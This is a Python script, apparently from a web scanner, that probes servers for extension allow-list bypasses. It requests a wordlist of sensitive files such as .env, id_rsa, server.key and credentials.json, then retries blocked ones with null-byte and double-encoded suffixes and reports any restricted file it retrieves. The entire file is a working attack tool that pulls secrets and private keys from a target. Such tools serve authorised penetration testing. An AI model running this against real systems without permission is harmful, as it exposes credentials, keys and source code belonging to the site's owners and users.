#!/usr/bin/env python3
"""Generic static-file extension-filter / null-byte bypass probe.

A server that serves files from a directory often enforces an *extension allow
list* (only .md/.pdf/...), returning 403 for anything else. That filter is bypassed
with universal tricks -- a null byte, double URL-encoding, or an appended allowed
extension -- that fool the extension check but still resolve to the real file on
disk (e.g. GET /dir/secret.bak -> 403, but /dir/secret.bak%2500.md -> 200 + the
.bak contents). This exposes source, backups, configs and keys.

The techniques are target-agnostic (null-byte injection, double-encoding, suffix
smuggling) and the candidate filenames are a generic sensitive-file wordlist --
exactly what a generic scanner carries. Nothing here is specific to a target.

Method (differential, low false-positive, parallel + hard-bounded):
  1. Candidate directories: the directories of discovered URLs (a served subpath,
     never the site root -- the root is an SPA catch-all, not a file filter).
  2. Phase 1 (parallel): plain-GET each generic sensitive filename under each dir;
     keep only those answered **403** -- an explicit filter to bypass (not 404,
     which an SPA catch-all also returns).
  3. Phase 2 (parallel): for each blocked file try bypass forms (`name%00.ext`,
     `name%2500.ext`, `name.ext`) with an allowed/served extension. PROVEN iff a
     bypass returns 200 with a non-empty body that is NOT the SPA index shell.

Read-only (GET only); writes nothing.

Usage:
    filter-bypass <seed-url> [<discovered-url> ...]
"""
import os, sys, re, urllib.request, urllib.parse, ssl
from concurrent.futures import ThreadPoolExecutor

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
MAX_DIRS = int(os.environ.get("NANOSTRIKE_FILTER_DIRS", "8"))
MAX_BLOCKED = int(os.environ.get("NANOSTRIKE_FILTER_BLOCKED", "12"))
WORKERS = int(os.environ.get("NANOSTRIKE_FILTER_WORKERS", "8"))
TIMEOUT = int(os.environ.get("NANOSTRIKE_FILTER_TIMEOUT", "5"))

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

SENSITIVE_FILES = [
    "package.json", "package.json.bak", "package-lock.json", "composer.json",
    ".env", ".env.bak", "config.json", "config.yml", "settings.py", "web.config",
    ".htaccess", "backup.zip", "db.sqlite", "id_rsa", "secrets.json",
    "credentials.json", "Dockerfile", ".git/config", "server.key",
]
FALLBACK_EXTS = ["md", "pdf"]
# Universal filter-bypass suffixes (the two null-byte forms that beat an
# extension allow list). {ext} = an allowed/served extension.
BYPASS = ["%2500.{ext}", "%00.{ext}"]
SPA_MARKERS = ("<app-root", "ng-version", "__nuxt__", 'id="root"', "<!doctype html>")


def req(url):
    r = urllib.request.Request(url, headers={"User-Agent": UA})
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(r, timeout=TIMEOUT, context=_SSL) as resp:
            return resp.status, resp.read(262144).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(65536).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


def is_spa_shell(body):
    low = body.lower()
    return any(m in low for m in SPA_MARKERS)


def candidate_dirs(seed, extra):
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    dirs = {}
    for u in [seed] + extra:
        pr = urllib.parse.urlparse(u)
        if not (pr.scheme and pr.path) or pr.path == "/":
            continue
        last = pr.path.rsplit("/", 1)[-1]
        d = pr.path.rsplit("/", 1)[0]
        if not d:                      # file directly under root -> skip (SPA)
            continue
        dirs.setdefault(d, set())
        if "." in last:
            ext = last.rsplit(".", 1)[-1].lower()
            if 1 <= len(ext) <= 5 and ext.isalnum():
                dirs[d].add(ext)
    return base, dirs


def main():
    if len(sys.argv) < 2:
        print("usage: filter-bypass <seed-url> [<url> ...]", file=sys.stderr)
        return 2
    seed = sys.argv[1]
    if not re.match(r"^https?://", seed):
        seed = "http://" + seed
    extra = sys.argv[2:]

    base, dirs = candidate_dirs(seed, extra)
    _, root_body = req(base + "/")
    dir_items = list(dirs.items())[:MAX_DIRS]
    print("[filter-bypass] %d candidate director(ies): %s"
          % (len(dir_items), [d for d, _ in dir_items]), file=sys.stderr)
    if not dir_items:
        print("[filter-bypass] no served subdirectory discovered — no claim", file=sys.stderr)
        return 0

    # Phase 0: parse any OPEN directory listing to add the real filenames it
    # exposes (generic -- any server that lists a directory). Bounded.
    listing_names = {}
    for d, _ in dir_items:
        ls, lbody = req(base + d + "/")
        if ls == 200 and lbody and not is_spa_shell(lbody):
            found = []
            for href in re.findall(r'href="([^"?#]+)"', lbody):
                fn = urllib.parse.unquote(href.rstrip("/").rsplit("/", 1)[-1])
                if fn and "." in fn and "/" not in fn and fn not in found:
                    found.append(fn)
            if found:
                listing_names[d] = found[:40]
                print("[filter-bypass] open listing at %s/ -> %d file name(s)"
                      % (d, len(found)), file=sys.stderr)

    # Phase 1 (parallel): which (dir, file) are explicitly BLOCKED (403)?
    plain = []
    for d, _ in dir_items:
        names = list(dict.fromkeys(SENSITIVE_FILES + listing_names.get(d, [])))
        for name in names:
            plain.append((d, name, base + d + "/" + urllib.parse.quote(name)))
    blocked = []
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        for (d, name, _u), (st, _b) in zip(plain, ex.map(lambda t: req(t[2]), plain)):
            if st == 403:
                blocked.append((d, name))
    blocked = blocked[:MAX_BLOCKED]
    print("[filter-bypass] %d explicitly-blocked (403) candidate file(s)" % len(blocked),
          file=sys.stderr)

    # Phase 2 (parallel): try bypass forms on each blocked file.
    jobs = []
    for d, name in blocked:
        exts = list(dict.fromkeys(list(dirs.get(d, set())) + FALLBACK_EXTS))[:2]
        for ext in exts:
            for tmpl in BYPASS:
                suffix = tmpl.format(ext=ext)
                u = base + d + "/" + urllib.parse.quote(name) + suffix
                jobs.append((d, name, suffix, u))

    proven = {}
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        results = list(ex.map(lambda t: req(t[3]), jobs))
    for (d, name, suffix, _u), (st, bb) in zip(jobs, results):
        key = (d, name)
        if key in proven:
            continue
        if st == 200 and bb and not is_spa_shell(bb) and bb != root_body:
            print("[PROVEN] File-filter bypass: GET %s (plain 403 -> bypass 200) "
                  "leaked restricted file %r (%d bytes)"
                  % (d + "/" + name + suffix, name, len(bb)))
            proven[key] = True

    print("[filter-bypass] %d blocked file(s) probed, %d filter bypass(es) proven"
          % (len(blocked), len(proven)), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
